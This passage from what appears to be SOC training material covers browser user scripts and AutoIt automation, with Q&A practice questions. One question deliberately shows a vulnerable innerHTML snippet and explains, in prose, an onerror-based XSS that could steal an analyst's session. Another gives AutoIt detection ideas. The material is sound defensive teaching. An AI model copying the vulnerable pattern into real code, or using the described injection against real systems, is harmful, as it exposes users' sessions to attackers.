    - **User-script managers had to adapt to Manifest V3.** In Chrome, extensions now run user scripts through the `chrome.userScripts` API, which the user must allow explicitly. From **Chrome 138**, that switch moved from the global Developer Mode toggle to a per-extension **Allow User Scripts** toggle on the extension's details page; before that, Developer Mode had to be on. If a user script "suddenly stopped working" after a browser update, check this first — and expect your browser-management team to control it by policy.
    - **AutoIt is now its own ATT&CK sub-technique.** ATT&CK added **T1059.010 (AutoHotKey & AutoIT)** in 2024, reflecting how much commodity malware (loaders and infostealers such as DarkGate and Lumma Stealer) uses it. Many EDR products now flag compiled AutoIt executables and `AutoIt3.exe` outside standard paths, so an unapproved SOC script may itself raise alerts.
    - **More alternatives for desktop automation.** Microsoft's **Power Automate for desktop** is included with Windows 11 and records and replays desktop and browser actions with a visual editor; **AutoHotkey v2** is the current version of the other classic scripting tool; Python libraries such as `pywinauto` drive Windows controls; and **Playwright** is the usual choice for scripting browsers. Which one is right depends mostly on what your organisation already approves.
    - **AI assistants write and operate.** Generative AI makes writing a first user script or AutoIt script much faster — describe the page structure and what you want — and "computer-use" AI agents can now operate desktop and browser interfaces themselves. Both still need the same review: AI-written scripts often use `innerHTML`, broad `@match` patterns and fixed sleeps, and an agent clicking through a case tool needs the same limits and logging as any other automation.

!!! warning "[Caution] What is wrong or risky to do the old way"
    - **Don't install scripts from public collections on a SOC browser.** A user script runs with full access to your SIEM and case tool session; an auto-updating script from a public site is a supply-chain risk exactly like the browser-extension compromises of late 2024. Use them to learn, then write or review your own.
    - **Don't use `@match *://*/*`, and don't request grants you don't need.** Scope each script to the one tool it fixes.
    - **Don't build HTML from alert text.** `innerHTML`, `eval` and `document.write` on attacker-controlled strings can run attacker code in your session.
    - **Don't treat client-side checks as controls.** A user-script validation is a reminder; real validation belongs on the server.
    - **Don't run AutoIt from Downloads or Temp, or store credentials in scripts.** Use an approved path and share so your own automation never looks like T1059.010 — and so real abuse stands out.
    - **Don't automate a GUI when an API exists.** GUI automation is the most fragile layer; it belongs last on the list, not first.

## Practice questions { #quiz }

### Question 1

A colleague writes a user script for the SIEM's alert page that turns every hostname into a link by doing `cell.innerHTML = '<a href="https://cmdb.saltbush.example/search?host=' + cell.textContent + '">' + cell.textContent + '</a>'`. It works in testing. What is the problem, how could an attacker exploit it, and how would you rewrite it?

??? success "Answer and explanation"
    The script takes text from the alert — which an attacker can influence (hostnames reported by a compromised machine, user agents, filenames, URL paths, email subjects) — and inserts it into the page as **HTML**. If that text contains markup such as an `<img>` element with an `onerror` handler, the browser creates the element and runs the attacker's JavaScript **inside the analyst's SIEM session**. That code could read data from the SIEM, act as the analyst, or send the session cookie to the attacker (T1539). The SIEM escaped the text safely; the user script undid that protection. It also builds the URL without encoding, so a value with `&` or `#` breaks the link. Rewrite: create the link with `document.createElement('a')`, set `a.href = base + encodeURIComponent(value)` and `a.textContent = value`, then replace or append it with `appendChild`. Also check that `@match` is narrow and the script has `@grant none`.

### Question 2

An AutoIt script that fills in a desktop application works perfectly when its author runs it, but on a colleague's laptop it sometimes types case numbers into the wrong field and once typed into an open chat window. The script uses `Run`, `Sleep(2000)`, `MouseClick` with screen coordinates and `Send`. Explain why it fails and how you would make it reliable.

??? success "Answer and explanation"
    Every part of it depends on the author's machine and timing. `Sleep(2000)` assumes the program always opens within two seconds; on a slower laptop the keystrokes are sent before the window exists, so they go to whatever had focus — the chat window. `MouseClick` with fixed coordinates assumes the same screen resolution, display scaling and window position; on another laptop the click lands on a different field. `Send` types into the focused control, so any pop-up or focus change misdirects the text, and characters like `+`, `^`, `!` and `#` in data are read as key modifiers. Fixes: identify the windows and controls with the Window Info tool; use `WinWaitActive` with a timeout (and stop if it returns 0) instead of `Sleep`; use `ControlClick` and `ControlSetText` with control identifiers instead of coordinates and `Send`; use the raw flag if you must `Send` literal text; and check after each step that the expected window is present, exiting with a clear error if not. Better still, ask whether the program has an import function or API.

### Question 3

Your detection engineer asks why the SOC's own AutoIt scripts matter to detection, and proposes simply excluding `AutoIt3.exe` from alerts "because the SOC uses it". What do you answer, and what would you put in place instead?

??? success "Answer and explanation"
    Excluding `AutoIt3.exe` everywhere would blind the SOC to a common attacker technique: loaders and stealers routinely run AutoIt scripts (ATT&CK T1059.010), often with a renamed copy of the interpreter in a user-writable folder. The fact that the SOC uses AutoIt is a reason to make its legitimate use **predictable**, not to ignore the program. Put in place: a single approved install path (for example `C:\Program Files (x86)\AutoIt3\`), scripts kept in a reviewed team share, use limited to SOC accounts, and application control allowing AutoIt only there. Then write a narrow exclusion — that path, that share in the command line, those users, launched from `explorer.exe` — and alert on everything else: `AutoIt3.exe` (by hash or by the file's `OriginalFileName` in Sysmon event 1) from `Temp`, `Downloads` or `AppData`; renamed copies; launches by non-SOC users; and parents such as `cmd.exe`, script hosts or Office applications. Process-creation logging (event 4688 with command line, or Sysmon event 1) must be enabled for any of this to work.

## Related { #related }

- [Micro-Automation in the Browser and Mailbox](forms-keywords.md) — form-fill profiles, templates, smart keywords, right-click lookups and form caching
- [Alerting Methods and Regular Expressions](../detection-rules/alerting-methods-regex.md) — building and testing regex patterns
- [SOAR Use Cases and Tools](../automation/use-cases-tools.md) — DIY scripting and API-based automation, the sturdier layer
- [Process Creation Events](../important-events/process-creation.md) — reading 4688 and Sysmon process events
- [Growth, Skills, Empowerment and Creativity](../soc-life/growth-skills-empowerment.md) — why fixing your own friction is part of a healthy SOC
- [Execution, Persistence and Discovery](../endpoint-attacks/execution-persistence-discovery.md) — how attackers use script interpreters
